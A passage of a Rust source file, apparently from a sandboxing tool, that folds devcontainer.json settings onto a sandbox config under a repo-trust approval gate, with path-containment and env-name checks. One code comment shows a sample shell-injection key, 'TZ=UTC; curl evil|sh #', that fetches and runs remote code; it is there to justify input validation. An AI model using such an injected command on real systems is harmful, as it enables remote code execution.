//! Fold a parsed [`DevContainer`] onto a [`SandboxConfig`] and emit its
//! lifecycle commands as provisioning steps.
//!
//! This is the seam between the pure devcontainer parser
//! ([`crate::devcontainer`]) and thegn's container machinery. It maps the
//! spec's container-shape fields onto the existing `[sandbox]` config — reusing
//! `image`, `mounts`, `ports`, `volumes`, `init_script`, `prepare` rather than
//! inventing parallel plumbing — and turns the lifecycle commands into the
//! right hook for each:
//!
//! | devcontainer            | thegn hook                        |
//! |-------------------------|--------------------------------------|
//! | `initializeCommand`     | `[sandbox] prepare` (host, one-time) |
//! | `onCreateCommand`       | one-time `StepKind::Exec`            |
//! | `updateContentCommand`  | one-time `StepKind::Exec`            |
//! | `postCreateCommand`     | one-time `StepKind::Exec`            |
//! | `postStartCommand`      | `[sandbox] init_script` (per pane)   |
//! | `postAttachCommand`     | `[sandbox] init_script` (per pane)   |
//!
//! `postStart`/`postAttach` collapse to `init_script`: a terminal multiplexer
//! has no separate "attach", and `init_script` running per-pane is the closest
//! honest analogue. This is the trust-*applying* half — deciding whether the
//! (repo-committed) declaration may be applied at all is `repo_trust`'s job; the
//! caller gates before calling here.

use std::fmt::Write as _;
use std::path::{Path, PathBuf};

use crate::config::SandboxConfig;
use crate::config_resolve::{Approvals, GatedRequest};
use crate::devcontainer::{
    self, Command, DevContainer, ImageSource, Mount, MountKind, SubstCtx, SubstitutionReport,
};
use crate::devcontainer_privilege::{PrivilegeRequest, RequestOrigin};
use crate::envplan::{ProvisionStep, StepKind};
use crate::sandbox::{Backend, BackendFamily};
use crate::sandbox_build::{self, SandboxBuild};
use crate::util::sh_quote;

use serde_json::json;

/// The default in-container path a devcontainer mounts the workspace at when
/// `workspaceFolder` is unset: `/workspaces/<repo-basename>`.
pub fn default_container_workspace_folder(local_workspace_folder: &str) -> String {
    let base = local_workspace_folder
        .trim_end_matches('/')
        .rsplit('/')
        .next()
        .filter(|s| !s.is_empty())
        .unwrap_or("workspace");
    format!("/workspaces/{base}")
}

/// Fold `dc`'s container-shape + per-session fields onto `sb`. Returns
/// human-facing warnings for anything that couldn't be represented (a caller
/// surfaces these via `model.status`). Does NOT touch `build`/`compose`/
/// `features` beyond the image reference — those are handled by their own
/// phases; `unsupported()` reports what was skipped.
///
/// Precedence: a value already pinned in `sb` (from user global/profile/
/// workspace config) wins over the devcontainer's — the devcontainer only fills
/// gaps and *adds* to the additive lists (mounts/ports/env). It never overrides
/// the user's hardening `profile`, `backend`, or `network`.
pub fn apply_to_sandbox(dc: &DevContainer, sb: &mut SandboxConfig, ctx: &SubstCtx) -> Vec<String> {
    let mut report = SubstitutionReport::default();
    let mut warnings = devcontainer::recognized_unapplied(dc).warnings();
    warnings.extend(fold_source(dc, sb));
    warnings.extend(fold_mounts(dc, sb, ctx, &|_| true, &mut report));
    fold_ports(dc, sb);
    fold_env_and_poststart(dc, sb, ctx, &|_| true, &mut report);
    fold_initialize(dc, sb, ctx, &|_| true, &mut report);
    warnings
}

/// Pure backend-family result for doctor and host launch planning.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum BackendHonorability {
    /// No image/build/compose source was declared.
    NotApplicable,
    /// The selected source can be consumed by this backend family.
    Honored,
    /// The source is a container shape but this backend cannot consume it.
    Degraded(BackendFamily),
}

/// Whether a devcontainer source can be honored by the resolved backend.
pub fn backend_honorability(dc: &DevContainer, family: BackendFamily) -> BackendHonorability {
    let has_source = match &dc.source {
        ImageSource::Image(image) => !image.is_empty(),
        ImageSource::Build(_) | ImageSource::Compose(_) => true,
    };
    if !has_source {
        BackendHonorability::NotApplicable
    } else if family == BackendFamily::Oci {
        BackendHonorability::Honored
    } else {
        BackendHonorability::Degraded(family)
    }
}

/// Backend-specific convenience for callers that already resolved a concrete
/// runtime backend.
pub fn backend_honorability_for(dc: &DevContainer, backend: Backend) -> BackendHonorability {
    backend_honorability(dc, backend.profile().family)
}

/// The result of a trust-gated overlay: what applied, what still needs the
/// user's approval, and any non-fatal warnings.
#[derive(Debug, Default)]
pub struct GatedOverlay {
    /// `devcontainer.*` requests not yet approved — the caller prompts (via the
    /// same `repo_trust` flow as a `.thegn.toml` overlay) and re-runs.
    pub pending: Vec<GatedRequest>,
    /// Human-facing warnings (unsupported mounts, phases not yet implemented).
    pub warnings: Vec<String>,
    /// One-time lifecycle steps (`onCreate`/`updateContent`/`postCreate`),
    /// present only when the `devcontainer.lifecycle` category is approved.
    pub steps: Vec<ProvisionStep>,
    /// Local environment reads denied by the effective passthrough allowlist.
    pub substitution: SubstitutionReport,
    /// Bind mounts that the raw devcontainer CLI cannot safely receive.
    /// Computed with the same substitution context as the native fold.
    pub raw_cli_mount_eligibility: RawCliMountEligibility,
}

/// Structured reason a bind declaration cannot be passed through to the
/// devcontainer CLI as raw config.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum RawCliMountDisposition {
    /// The bind reaches an engine socket or thegn control/state path.
    Refused,
    /// The native mount representation skips this bind declaration.
    Skipped,
}

/// One unsafe or skipped bind declaration, indexed into `DevContainer::mounts`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct RawCliMountIssue {
    /// Zero-based index in `DevContainer::mounts`.
    pub index: usize,
    /// Why the original declaration cannot be passed through.
    pub disposition: RawCliMountDisposition,
}

/// Whether every bind declaration can safely be passed to the raw CLI.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct RawCliMountEligibility {
    /// Refused and skipped bind declarations.
    pub issues: Vec<RawCliMountIssue>,
}

impl RawCliMountEligibility {
    /// True when the raw CLI would preserve the native bind-mount decision.
    pub fn is_eligible(&self) -> bool {
        self.issues.is_empty()
    }
}

/// Fold a devcontainer onto `sb` **subject to the repo-trust gate**: each
/// category (`image`/`build`/`compose`/`mounts`/`ports`/`lifecycle`) applies
/// only if the user has approved its [`GatedRequest`]; unapproved categories go
/// to `pending` and are NOT applied. `containerEnv`/`remoteEnv` are literal
/// values (no host-env widening), so they apply ungated. Same trust machinery
/// as [`crate::config_resolve::classify_repo_overlay`] — a repo-committed
/// devcontainer.json bearing arbitrary build/lifecycle commands is never
/// silently applied.
pub fn apply_gated(
    dc: &DevContainer,
    sb: &mut SandboxConfig,
    ctx: &SubstCtx,
    workdir: &str,
    approvals: &Approvals,
) -> GatedOverlay {
    apply_gated_with_policy(dc, sb, ctx, workdir, approvals, &|_| true)
}

/// Trust-gated fold with the effective sandbox local-environment allowlist.
pub fn apply_gated_with_policy(
    dc: &DevContainer,
    sb: &mut SandboxConfig,
    ctx: &SubstCtx,
    workdir: &str,
    approvals: &Approvals,
    local_env_allowed: &dyn Fn(&str) -> bool,
) -> GatedOverlay {
    let mut o = GatedOverlay::default();
    let ok = |req: &GatedRequest, o: &mut GatedOverlay| {
        let approved = approvals.is_approved(req);
        if !approved {
            o.pending.push(req.clone());
        }
        approved
    };

    o.warnings = devcontainer::recognized_unapplied(dc).warnings();
    // Protected binds are classified once, with the real context, before any
    // approval: the same flags shape the mounts request and the fold, so an
    // approval never covers a mount that was not in its value.
    let (privileged_mounts, refusals, raw_cli_mount_eligibility) =
        classify_privileged_mounts(dc, ctx, local_env_allowed, &mut o.substitution);
    o.warnings.extend(refusals);
    o.raw_cli_mount_eligibility = raw_cli_mount_eligibility;

    // image / build / compose
    if let Some(req) = source_request(dc)
        && ok(&req, &mut o)
    {
        o.warnings.extend(fold_source(dc, sb));
    }

    // mounts
    if let Some(req) = mounts_request_excluding(dc, &privileged_mounts)
        && ok(&req, &mut o)
    {
        o.warnings.extend(fold_mounts_excluding(
            dc,
            sb,
            ctx,
            local_env_allowed,
            &mut o.substitution,
            &privileged_mounts,
        ));
    }

    // ports
    if let Some(req) = ports_request(dc)
        && ok(&req, &mut o)
    {
        fold_ports(dc, sb);
    }

    // env always applies (literal values); postStart/postAttach + initialize +
    // the one-time steps are all part of the single lifecycle category. Emit
    // postStart before env so the env exports, prepended last, run first in
    // init_script.
    if let Some(req) = lifecycle_request(dc)
        && ok(&req, &mut o)
    {
        fold_poststart(dc, sb, ctx, local_env_allowed, &mut o.substitution);
        fold_initialize(dc, sb, ctx, local_env_allowed, &mut o.substitution);
        o.steps =
            lifecycle_steps_with_policy(dc, workdir, ctx, local_env_allowed, &mut o.substitution);
    }
    fold_env(dc, sb, ctx, local_env_allowed, &mut o.substitution);

    // features: gate only — the install steps are emitted by the provisioner
    // via `gated_feature_steps` (they run in-container, not at overlay time).
    if let Some(req) = features_request(dc) {
        let _ = ok(&req, &mut o);
    }

    o
}

/// The one-time lifecycle steps (`onCreate` → `updateContent` → `postCreate`)
/// as ordered [`ProvisionStep`]s, to be appended to an `EnvPlan` by the applier
/// after `envplan::plan`. Each runs in `workdir`. Ids are stable for
/// idempotence + the loading screen.
pub fn lifecycle_steps(dc: &DevContainer, workdir: &str, ctx: &SubstCtx) -> Vec<ProvisionStep> {
    let mut report = SubstitutionReport::default();
    lifecycle_steps_with_policy(dc, workdir, ctx, &|_| true, &mut report)
}

fn lifecycle_steps_with_policy(
    dc: &DevContainer,
    workdir: &str,
    ctx: &SubstCtx,
    local_env_allowed: &dyn Fn(&str) -> bool,
    report: &mut SubstitutionReport,
) -> Vec<ProvisionStep> {
    let mut steps = Vec::new();
    let wd = sh_quote(workdir);
    let mut emit = |hook: &str, cmds: &[Command], steps: &mut Vec<ProvisionStep>| {
        for (i, cmd) in cmds.iter().enumerate() {
            let script = format!(
                "cd {wd} && {}",
                command_to_shell(dc, cmd, ctx, local_env_allowed, report)
            );
            steps.push(ProvisionStep {
                id: format!("devcontainer.{hook}.{i}"),
                label: format!("devcontainer: {hook}Command"),
                kind: StepKind::Exec(script),
            });
        }
    };
    emit("onCreate", &dc.lifecycle.on_create, &mut steps);
    emit("updateContent", &dc.lifecycle.update_content, &mut steps);
    emit("postCreate", &dc.lifecycle.post_create, &mut steps);
    steps
}

/// The trust-gated one-time lifecycle steps for the provisioner to append after
/// `envplan::plan`. Empty when the `devcontainer.lifecycle` category isn't
/// approved (the container-shape overlay surfaces the pending request; the
/// provisioner just skips the steps until then).
pub fn gated_steps(
    dc: &DevContainer,
    workdir: &str,
    ctx: &SubstCtx,
    approvals: &Approvals,
) -> Vec<ProvisionStep> {
    let mut report = SubstitutionReport::default();
    gated_steps_with_policy(dc, workdir, ctx, approvals, &|_| true, &mut report)
}

fn gated_steps_with_policy(
    dc: &DevContainer,
    workdir: &str,
    ctx: &SubstCtx,
    approvals: &Approvals,
    local_env_allowed: &dyn Fn(&str) -> bool,
    report: &mut SubstitutionReport,
) -> Vec<ProvisionStep> {
    match lifecycle_request(dc) {
        Some(req) if !approvals.is_approved(&req) => Vec::new(),
        _ => lifecycle_steps_with_policy(dc, workdir, ctx, local_env_allowed, report),
    }
}

/// The trust-gated feature-install steps for the provisioner (ordered; run
/// after the toolchain, before lifecycle commands). Empty when there are no
/// features or the `devcontainer.features` category isn't approved.
pub fn gated_feature_steps(
    dc: &DevContainer,
    remote_user: &str,
    approvals: &Approvals,
) -> Vec<ProvisionStep> {
    match features_request(dc) {
        Some(req) if !approvals.is_approved(&req) => Vec::new(),
        _ => crate::devcontainer_features::feature_steps(dc, remote_user),
    }
}

// ---- per-category folds ---------------------------------------------------

/// Resolve the image source onto `sb`: a plain `image` fills `sb.image`; a
/// `build` sets `sb.image` to a content-addressed tag + `sb.build`; a compose
/// source is deferred to its phase (warned).
fn fold_source(dc: &DevContainer, sb: &mut SandboxConfig) -> Vec<String> {
    match &dc.source {
        ImageSource::Image(img) => {
            fold_image(dc, sb);
            // A devcontainer image is self-contained — don't shadow its `/usr`,
            // `/bin`, etc. with the host toolchain (`auto_caches` injection).
            if !img.is_empty() {
                sb.auto_caches = false;
            }
            Vec::new()
        }
        ImageSource::Build(b) => {
            let w = fold_build(dc, b, sb);
            sb.auto_caches = false;
            w
        }
        ImageSource::Compose(c) => {
            let w = fold_compose(dc, c, sb);
            sb.auto_caches = false;
            w
        }
    }
}

/// Encode a devcontainer compose source into `sb.compose` (paths resolved
/// against the devcontainer dir). No-op when the user already set a compose file.
fn fold_compose(
    dc: &DevContainer,
    c: &crate::devcontainer::Compose,
    sb: &mut SandboxConfig,
) -> Vec<String> {
    if sb.compose.is_some() {
        return Vec::new();
    }
    let Some(dir) = &dc.config_dir else {
        return vec![
            "devcontainer: `dockerComposeFile` needs a resolved config dir (skipped)".into(),
        ];
    };
    let files: Vec<String> = match c
        .files
        .iter()
        .map(|f| resolve_under(dir, f))
        .collect::<Result<Vec<String>, _>>()
    {
        Ok(files) => files,
        Err(error) => {
            return vec![format!(
                "devcontainer: `dockerComposeFile` {error} (skipped)"
            )];
        }
    };
    let cs = crate::sandbox_compose::ComposeSpec {
        files,
        service: (!c.service.is_empty()).then(|| c.service.clone()),
        run_services: c.run_services.clone(),
    };
    sb.compose = Some(cs.encode());
    // A compose service's mounts/ports come from the compose file, not from
    // thegn's `run` opts — note the gap so it isn't silently dropped.
    let mut warns = Vec::new();
    if !dc.mounts.is_empty() || !dc.forward_ports.is_empty() {
        warns.push(
            "devcontainer: mounts/forwardPorts on a compose service are governed by the \
             compose file, not applied by thegn"
                .into(),
        );
    }
    warns
}

fn fold_image(dc: &DevContainer, sb: &mut SandboxConfig) {
    if let ImageSource::Image(img) = &dc.source
        && !img.is_empty()
        && sb.image.is_empty()
    {
        sb.image = img.clone();
    }
}

/// Turn a devcontainer `build` block into a [`SandboxBuild`] on `sb` (paths
/// resolved against the devcontainer directory) + a content-addressed
/// `sb.image` tag. Dockerfile hash failures keep the build and return a
/// declaration-only tag warning. No-op when the user pinned an image (their
/// choice wins) or the config dir is unknown (bare-text parse).
fn fold_build(
    dc: &DevContainer,
    b: &crate::devcontainer::Build,
    sb: &mut SandboxConfig,
) -> Vec<String> {
    if !sb.image.is_empty() {
        return Vec::new();
    }
    let Some(dir) = &dc.config_dir else {
        return vec!["devcontainer: `build` needs a resolved config dir (skipped)".into()];
    };
    let (dockerfile, context) = match (
        resolve_under(dir, &b.dockerfile),
        resolve_under(dir, &b.context),
    ) {
        (Ok(dockerfile), Ok(context)) => (dockerfile, context),
        (Err(error), _) | (_, Err(error)) => {
            return vec![format!("devcontainer: build path {error} (skipped)")];
        }
    };
    let mut warnings = Vec::new();
    let mut args = b.args.clone();
    args.retain(|key, _| {
        let valid = !key.is_empty() && !key.contains('=');
        if !valid {
            warnings.push(format!(
                "devcontainer: build arg key {key:?} is empty or contains `=` (skipped)"
            ));
        }
        valid
    });
    let build = SandboxBuild {
        dockerfile,
        context,
        args,
        target: b.target.clone(),
    };
    let dockerfile_sha256 = sandbox_build::dockerfile_sha256(Path::new(&build.dockerfile));
    let digest = match dockerfile_sha256 {
        Ok(digest) => Some(digest),
        Err(error) => {
            warnings.push(format!(
                "devcontainer: could not hash Dockerfile {} ({error}); its bytes are omitted from the image tag",
                build.dockerfile
            ));
            None
        }
    };
    let context_digest = match sandbox_build::context_sha256(Path::new(&build.context)) {
        Ok(digest) => Some(digest),
        Err(error) => {
            warnings.push(format!(
                "devcontainer: could not digest build context {} ({error}); the image tag covers the Dockerfile (when readable) and build declaration only",
                build.context
            ));
            None
        }
    };
    sb.image = sandbox_build::content_tag(
        &tag_basename(dir),
        &build,
        digest.as_deref(),
        context_digest.as_deref(),
    );
    sb.build = Some(build);
    warnings
}

/// Resolve a repo-authored path below the devcontainer directory. Traversal,
/// absolute paths, and symlink components whose canonical target leaves the
/// repository are refused before the path is lowered for a provider.
fn resolve_under(dir: &Path, p: &str) -> Result<String, &'static str> {
    let pp = Path::new(p);
    if pp.is_absolute() {
        return Err("is absolute");
    }
    if pp.components().any(|component| {
        matches!(
            component,
            std::path::Component::ParentDir
                | std::path::Component::RootDir
                | std::path::Component::Prefix(_)
        )
    }) {
        return Err("uses parent traversal");
    }
    let root = repository_root(dir);
    let resolved = if p.is_empty() || p == "." {
        dir.to_path_buf()
    } else {
        dir.join(pp)
    };
    let canonical_root = root
        .canonicalize()
        .map_err(|_| "cannot verify repository containment")?;
    let relative = resolved
        .strip_prefix(&root)
        .map_err(|_| "escapes the repository")?;
    let mut current = canonical_root.clone();
    for component in relative.components() {
        if let std::path::Component::Normal(part) = component {
            current.push(part);
            match std::fs::symlink_metadata(&current) {
                Ok(metadata) if metadata.file_type().is_symlink() => {
                    // A symlink is fine while its canonical target stays inside
                    // the canonical repository root.
                    match current.canonicalize() {
                        Ok(target) if target.starts_with(&canonical_root) => {}
                        Ok(_) => return Err("escapes the repository through a symlink"),
                        Err(_) => return Err("cannot verify repository containment"),
                    }
                }
                Ok(_) => {}
                Err(error) if error.kind() == std::io::ErrorKind::NotFound => break,
                Err(_) => return Err("cannot verify repository containment"),
            }
        }
    }
    resolved.to_str().map(str::to_owned).ok_or("is not valid UTF-8")
}

fn repository_root(dir: &Path) -> PathBuf {
    if dir.file_name().is_some_and(|name| name == ".devcontainer") {
        return dir.parent().unwrap_or(dir).to_path_buf();
    }
    if dir
        .parent()
        .and_then(Path::file_name)
        .is_some_and(|name| name == ".devcontainer")
    {
        return dir
            .parent()
            .and_then(Path::parent)
            .unwrap_or(dir)
            .to_path_buf();
    }
    dir.to_path_buf()
}

/// A human tag hint from the config dir: the worktree/project name (the parent
/// of a `.devcontainer/` folder), not the literal `.devcontainer`.
fn tag_basename(dir: &Path) -> String {
    let name = dir.file_name().map(|s| s.to_string_lossy().into_owned());
    match name.as_deref() {
        Some(".devcontainer") => dir
            .parent()
            .and_then(|p| p.file_name())
            .map(|s| s.to_string_lossy().into_owned())
            .unwrap_or_else(|| "img".into()),
        Some(n) => n.to_string(),
        None => "img".into(),
    }
}

fn fold_mounts(
    dc: &DevContainer,
    sb: &mut SandboxConfig,
    ctx: &SubstCtx,
    local_env_allowed: &dyn Fn(&str) -> bool,
    report: &mut SubstitutionReport,
) -> Vec<String> {
    fold_mounts_excluding(dc, sb, ctx, local_env_allowed, report, &[])
}

/// Fold every mount except those flagged in `skip` (already refused and
/// reported by the caller). A mount that turns privileged between the
/// caller's classification and this fold is still refused here.
fn fold_mounts_excluding(
    dc: &DevContainer,
    sb: &mut SandboxConfig,
    ctx: &SubstCtx,
    local_env_allowed: &dyn Fn(&str) -> bool,
    report: &mut SubstitutionReport,
    skip: &[bool],
) -> Vec<String> {
    let mut warnings = Vec::new();
    for (index, m) in dc.mounts.iter().enumerate() {
        if skip.get(index).copied().unwrap_or(false) {
            continue;
        }
        match mount_to_sandbox(m, index, ctx, local_env_allowed, report, dc) {
            MountOutcome::Bind(spec) => {
                if !sb.mounts.contains(&spec) {
                    sb.mounts.push(spec);
                }
            }
            MountOutcome::Volume {
                name,
                dest,
                readonly,
            } => {
                if readonly {
                    warnings.push(format!(
                        "devcontainer: read-only volume '{name}' mounted read-write (unsupported)"
                    ));
                }
                if let std::collections::hash_map::Entry::Vacant(entry) =
                    sb.volumes.entry(name.clone())
                {
                    entry.insert(dest);
                    if let Some(id) = config_devcontainer_id(dc) {
                        sb.volume_owners.insert(name, id);
                    }
                }
            }
            MountOutcome::Unsupported(why) => warnings.push(why),
            MountOutcome::Privilege(request, origin) => {
                warnings.push(privilege_refusal(&request, &origin));
            }
        }
    }
    warnings
}

fn fold_ports(dc: &DevContainer, sb: &mut SandboxConfig) {
    for p in &dc.forward_ports {
        if !sb.ports.contains(p) {
            sb.ports.push(p.clone());
        }
    }
}

/// `containerEnv` + `remoteEnv` → `export` lines prepended to `init_script`.
/// Literal values, not host-env passthrough keys, so this never widens the
/// passthrough allow-list. containerEnv first so remoteEnv may reference it.
fn fold_env(
    dc: &DevContainer,
    sb: &mut SandboxConfig,
    ctx: &SubstCtx,
    local_env_allowed: &dyn Fn(&str) -> bool,
    report: &mut SubstitutionReport,
) {
    let mut exports = String::new();
    for (k, v) in dc.container_env.iter().chain(dc.remote_env.iter()) {
        // The value is sh_quote'd, but the KEY is pasted verbatim into
        // `export {k}=…`. A repo-committed devcontainer.json is attacker-
        // controlled, and env applies UNGATED (literal values), so a crafted
        // key like `TZ=UTC; curl evil|sh #` would inject shell. Only accept
        // POSIX env-name keys; drop + warn on anything else so the gate can't
        // be bypassed through the env channel.
        if !is_valid_env_name(k) {
            tracing::warn!(key = %k, "devcontainer: dropping env with non-identifier name");
            continue;
        }
        writeln!(
            exports,
            "export {}={}",
            k,
            sh_quote(&ctx_subst(dc, v, ctx, local_env_allowed, report))
        )
        .expect("writing to String cannot fail");
    }
    prepend_init(sb, exports);
}

/// True when `k` is a POSIX-portable environment-variable name
/// (`[A-Za-z_][A-Za-z0-9_]*`) — the only shape safe to paste after `export `.
fn is_valid_env_name(k: &str) -> bool {
    let mut chars = k.chars();
    matches!(chars.next(), Some(c) if c == '_' || c.is_ascii_alphabetic())
        && chars.all(|c| c == '_' || c.is_ascii_alphanumeric())
}

/// `postStart` + `postAttach` → `init_script` (per-pane). A multiplexer has no
/// separate attach, so both collapse here.
fn fold_poststart(
    dc: &DevContainer,
    sb: &mut SandboxConfig,
    ctx: &SubstCtx,
    local_env_allowed: &dyn Fn(&str) -> bool,
    report: &mut SubstitutionReport,
) {
    let mut lines = String::new();
    for cmd in dc
        .lifecycle
        .post_start
        .iter()
        .chain(dc.lifecycle.post_attach.iter())
    {
        lines.push_str(&command_to_shell(dc, cmd, ctx, local_env_allowed, report));
        lines.push('\n');
    }
    prepend_init(sb, lines);
}

/// Convenience for the ungated all-in-one path: postStart + env together.
/// postStart is prepended first so the env exports, prepended after it, run
/// before the postStart commands in `init_script`.
fn fold_env_and_poststart(
    dc: &DevContainer,
    sb: &mut SandboxConfig,
    ctx: &SubstCtx,
    local_env_allowed: &dyn Fn(&str) -> bool,
    report: &mut SubstitutionReport,
) {
    fold_poststart(dc, sb, ctx, local_env_allowed, report);
    fold_env(dc, sb, ctx, local_env_allowed, report);
}

/// `initializeCommand` → host-side `prepare` (one-time, before the container).
fn fold_initialize(
    dc: &DevContainer,
    sb: &mut SandboxConfig,
    ctx: &SubstCtx,
    local_env_allowed: &dyn Fn(&str) -> bool,
    report: &mut SubstitutionReport,
) {
    for cmd in &dc.lifecycle.initialize {
        let line = command_to_shell(dc, cmd, ctx, local_env_allowed, report);
        if !sb.prepare.contains(&line) {
            sb.prepare.push(line);
        }
    }
}

fn prepend_init(sb: &mut SandboxConfig, extra: String) {
    if extra.is_empty() {
        return;
    }
    if sb.init_script.is_empty() {
        sb.init_script = extra;
    } else {
        sb.init_script = format!("{}\n{extra}", sb.init_script);
    }
}

// ---- trust-gate request builders ------------------------------------------
//
// Requests are keyed on the RAW (pre-substitution) declaration so the canonical
// trust key is stable across machines/paths; a change to the devcontainer.json
// changes the canonical value and re-prompts.

/// All `devcontainer.*` requests this declaration would make (for a "review
/// before trusting" listing).
pub fn gate_requests(dc: &DevContainer) -> Vec<GatedRequest> {
    [
        source_request(dc),
        mounts_request(dc),
        ports_request(dc),
        lifecycle_request(dc),
        features_request(dc),
    ]
    .into_iter()
    .flatten()
    .collect()
}

fn source_request(dc: &DevContainer) -> Option<GatedRequest> {
    match &dc.source {
        ImageSource::Image(img) if !img.is_empty() => Some(GatedRequest {
            key: "devcontainer.image".into(),
            value: json!(img),
            summary: format!("run in devcontainer image `{img}`"),
        }),
        ImageSource::Image(_) => None,
        ImageSource::Build(b) => Some(GatedRequest {
            key: "devcontainer.build".into(),
            value: json!({
                "dockerfile": b.dockerfile,
                "context": b.context,
                "target": b.target,
                "args": b.args,
            }),
            summary: format!("build devcontainer image from `{}`", b.dockerfile),
        }),
        ImageSource::Compose(c) => Some(GatedRequest {
            key: "devcontainer.compose".into(),
            value: json!({ "files": c.files, "service": c.service, "runServices": c.run_services }),
            summary: format!(
                "start docker-compose service `{}` from {}",
                c.service,
                c.files.join(", ")
            ),
        }),
    }
}

/// The generic mounts request for a review listing, which has no workspace
/// context: protected binds are classified with an empty workspace folder.
/// `apply_gated_with_policy` rebuilds the request from its own classification
/// (see `mounts_request_excluding`), so a listing that classified differently
/// only re-prompts; it never widens what applies.
fn mounts_request(dc: &DevContainer) -> Option<GatedRequest> {
    let privileged: Vec<bool> = dc
        .mounts
        .iter()
        .map(|mount| mount_request_is_engine_socket(dc, mount))
        .collect();
    mounts_request_excluding(dc, &privileged)
}

/// The generic mounts request over every mount whose `privileged` flag is
/// false (a missing flag counts as not privileged).
fn mounts_request_excluding(dc: &DevContainer, privileged: &[bool]) -> Option<GatedRequest> {
    let mounts: Vec<&Mount> = dc
        .mounts
        .iter()
        .enumerate()
        .filter(|(index, _)| !privileged.get(*index).copied().unwrap_or(false))
        .map(|(_, mount)| mount)
        .collect();
    if mounts.is_empty() {
        return None;
    }
    let raw: Vec<serde_json::Value> = mounts
        .iter()
        .map(|m| {
            json!({
                "src": m.source,
                "dst": m.target,
                "type": mount_kind_str(m.kind),
                "ro": m.readonly,
            })
        })
        .collect();
    let summary = mounts
        .iter()
        .map(|m| match &m.source {
            Some(s) => format!("{s} → {}", m.target),
            None => m.target.clone(),
        })
        .collect::<Vec<_>>()
        .join(", ");
    Some(GatedRequest {
        key: "devcontainer.mounts".into(),
        value: json!(raw),
        summary: format!("mount {summary}"),
    })
}

fn ports_request(dc: &DevContainer) -> Option<GatedRequest> {
    if dc.forward_ports.is_empty() {
        return None;
    }
    Some(GatedRequest {
        key: "devcontainer.ports".into(),
        value: json!(dc.forward_ports),
        summary: format!("forward ports {}", dc.forward_ports.join(", ")),
    })
}

fn lifecycle_request(dc: &DevContainer) -> Option<GatedRequest> {
    if dc.lifecycle.is_empty() {
        return None;
    }
    let disp = |cmds: &[Command]| -> Vec<String> { cmds.iter().map(command_display).collect() };
    // The trust key keeps the command's form: an argv array and a shell string
    // with the same text run differently, so they never share an approval.
    let keys =
        |cmds: &[Command]| -> Vec<serde_json::Value> { cmds.iter().map(command_key).collect() };
    let value = json!({
        "format": 2,
        "commands": {
            "initialize": keys(&dc.lifecycle.initialize),
            "onCreate": keys(&dc.lifecycle.on_create),
            "updateContent": keys(&dc.lifecycle.update_content),
            "postCreate": keys(&dc.lifecycle.post_create),
            "postStart": keys(&dc.lifecycle.post_start),
            "postAttach": keys(&dc.lifecycle.post_attach),
        },
    });
    // The summary highlights host execution — `initializeCommand` runs on the
    // HOST (outside any sandbox), which is strictly more dangerous.
    let mut parts = Vec::new();
    if !dc.lifecycle.initialize.is_empty() {
        parts.push(format!(
            "ON HOST: {}",
            disp(&dc.lifecycle.initialize).join("; ")
        ));
    }
    let in_ctr: Vec<String> = disp(&dc.lifecycle.on_create)
        .into_iter()
        .chain(disp(&dc.lifecycle.update_content))
        .chain(disp(&dc.lifecycle.post_create))
        .chain(disp(&dc.lifecycle.post_start))
        .chain(disp(&dc.lifecycle.post_attach))
        .collect();
    if !in_ctr.is_empty() {
        parts.push(format!("in container: {}", in_ctr.join("; ")));
    }
    Some(GatedRequest {
        key: "devcontainer.lifecycle".into(),
        value,
        summary: format!(
            "run devcontainer lifecycle commands — {}",
            parts.join(" | ")
        ),
    })
}

fn features_request(dc: &DevContainer) -> Option<GatedRequest> {
    if dc.features.is_empty() {
        return None;
    }
    let ids: Vec<String> = dc.features.keys().cloned().collect();
    // Options are exported to each feature's install.sh and the override
    // changes install order, so both are part of what the user approves.
    Some(GatedRequest {
        key: "devcontainer.features".into(),
        value: json!({
            "features": dc.features,
            "overrideFeatureInstallOrder": dc.override_feature_install_order,
        }),
        summary: format!("install devcontainer features: {}", ids.join(", ")),
    })
}

fn mount_kind_str(k: MountKind) -> &'static str {
    match k {
        MountKind::Bind => "bind",
        MountKind::Volume => "volume",
        MountKind::Tmpfs => "tmpfs",
    }
}

/// Raw (unsubstituted) one-line display of a command, for trust summaries.
/// Argv elements are shell-quoted so element boundaries stay visible.
fn command_display(cmd: &Command) -> String {
    match cmd {
        Command::Shell(s) => s.clone(),
        Command::Argv(v) => crate::util::sh_join(v),
    }
}

/// Raw (unsubstituted) trust-key form of a command: a shell string stays a
/// JSON string, an argv stays a JSON array.
fn command_key(cmd: &Command) -> serde_json::Value {
    match cmd {
        Command::Shell(s) => json!(s),
        Command::Argv(v) => json!(v),
    }
}

// ---- internals ------------------------------------------------------------

enum MountOutcome {
    Bind(String),
    Privilege(PrivilegeRequest, RequestOrigin),
    Volume {
        name: String,
        dest: String,
        readonly: bool,
    },
    Unsupported(String),
}

fn mount_to_sandbox(
    m: &Mount,
    index: usize,
    ctx: &SubstCtx,
    local_env_allowed: &dyn Fn(&str) -> bool,
    report: &mut SubstitutionReport,
    dc: &DevContainer,
) -> MountOutcome {
    let target = ctx_subst(dc, &m.target, ctx, local_env_allowed, report);
    match m.kind {
        MountKind::Bind => match &m.source {
            Some(src) => {
                let src = ctx_subst(dc, src, ctx, local_env_allowed, report);
                // The bind is lowered to a `src:target[:ro]` spec that is split
                // on `:`; a colon in either half would re-split into a
                // different host path than the one checked below.
                if src.contains(':') {
                    return MountOutcome::Unsupported(format!(
                        "devcontainer: bind mount #{} source contains ':' (skipped)",
                        index + 1
                    ));
                }
                if target.contains(':') {
                    return MountOutcome::Unsupported(format!(
                        "devcontainer: bind mount #{} target contains ':' (skipped)",
                        index + 1
                    ));
                }
                if let Some(request) = engine_socket_request(&src) {
                    return MountOutcome::Privilege(request, RequestOrigin::RepoFile);
                }
                let mut spec = format!("{src}:{target}");
                if m.readonly {
                    spec.push_str(":ro");
                }
                MountOutcome::Bind(spec)
            }
            None => MountOutcome::Unsupported(format!(
                "devcontainer: bind mount to '{target}' has no source (skipped)"
            )),
        },
        MountKind::Volume => match &m.source {
            Some(name) => MountOutcome::Volume {
                name: ctx_subst(dc, name, ctx, local_env_allowed, report),
                dest: target,
                readonly: m.readonly,
            },
            None => MountOutcome::Unsupported(format!(
                "devcontainer: anonymous volume at '{target}' (skipped)"
            )),
        },
        MountKind::Tmpfs => {
